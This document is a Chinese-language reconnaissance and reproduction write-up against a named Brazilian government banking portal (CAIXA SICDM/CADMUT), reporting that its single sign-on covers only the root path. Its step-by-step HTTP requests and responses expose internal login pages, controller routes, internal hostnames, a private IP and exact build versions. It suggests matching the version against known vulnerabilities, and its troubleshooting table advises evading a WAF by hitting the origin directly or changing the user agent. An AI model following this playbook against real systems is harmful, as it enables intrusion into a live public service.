# CAIXA SICDM/CADMUT：SSO 门禁只覆盖根路径 → 内部登录页/路由/内网环境泄露

## 指纹
- `Server: JBoss-EAP/7`、`X-Powered-By: Undertow/1`，前置 Apache/2.4.46
- 站点根 302 → `https://acessoseguro.caixa.gov.br/internet.do?segmento=CONVENIADO01&urlCallback=.../sicdm/ReceberParametros`

## 复现
```
# 0) 根路径：SSO 生效，同时泄露内网 IP
GET / HTTP/1.1
Host: cadastromutuarios.caixa.gov.br
→ 302 Location: https://acessoseguro.../internet.do?...
  Set-Cookie: NSC_MC_WT_10.216.142.3_TTM_443=...

# 1) 直接打子路径：匿名 200 登录页
GET /sicdm/ HTTP/1.1
→ 200, Server: JBoss-EAP/7, Content-Length: 5539
  <title>Acesso ao CADMUT</title>
  <input type="text" name="nuPis" maxlength="11">
  <input type="password" name="senha" maxlength="8">
  var urlDES="https://des.web.corerj.caixa:8665/sicdm/login_form.jsp";
  var urlTQS="https://tqs.web.corerj.caixa:8665/sicdm/login_form.jsp";
  var urlHMP="https://sicdm.inter.hmp.corerj.caixa/sicdm/login_form.jsp";

# 2) 内部业务菜单与 13 条控制器路由
GET /sicdm/index.jsp HTTP/1.1
→ 200, Content-Length: 2009
  <title>SICDM</title>
  <a href="/sicdm/CDM/WEB/002/control.do">PRÉ-QUALIFICAÇÃO</a>
  <a href="/sicdm/CDM/WEB/006/control.do">DEMONSTRATIVO DE CONTRATOS CADMUT</a>
  ... /sicdm/CDM/WEB/001..013/control.do（共 13 条）

# 3) 精确构建信息
GET /sicdm/js/infoBuild.js HTTP/1.1
→ 200, 332B
  var VERSAO_SISTEMA='01.01.02.036'; var BUILD_NUMBER='170';
  var JOB_NAME='SICDM_JBOSS7'; var BUILD_TIMESTAMP='2024-07-18 11:33:55 BRT';

# 4) 边界对照：业务控制器仍被会话过滤器挡住
GET /sicdm/CDM/WEB/009/control.do HTTP/1.1
→ 200, Content-Length: 1267
  <title>CADMUT - Acesso Negado</title>
  Tempo de inatividade esgotado! Sua sessão foi encerrada!
```

## 判据
1. 根路径 302 → SSO，子路径 /sicdm/ 与 /sicdm/index.jsp 直接 200；
2. index.jsp 列出内部 control.do 路由 + 登录页内联 JS 含内网环境主机；
3. infoBuild.js 给出精确版本/构建号；
4. 任一 control.do 返回固定的「Acesso Negado」页 → 仅信息泄露。

## 影响
- 内网环境 URL（des/tqs/hmp）与私网 IP、集群节点名、宽松 CORS；
- 精确版本 01.01.02.036 / BUILD 170 / JOB SICDM_JBOSS7，可直接用于匹配已知漏洞；
- 未取得客户数据。

## 失败排查
| 现象 | 原因 |
|---|---|
| /sicdm/ 也 302 | 门禁已覆盖全路径 |
| 404 | 应用上下文不是 /sicdm/ |
| 403 / 挑战页 | 边缘 WAF，需直连源站或换 UA |
| control.do 回业务数据 | 升级为越权，另立案 |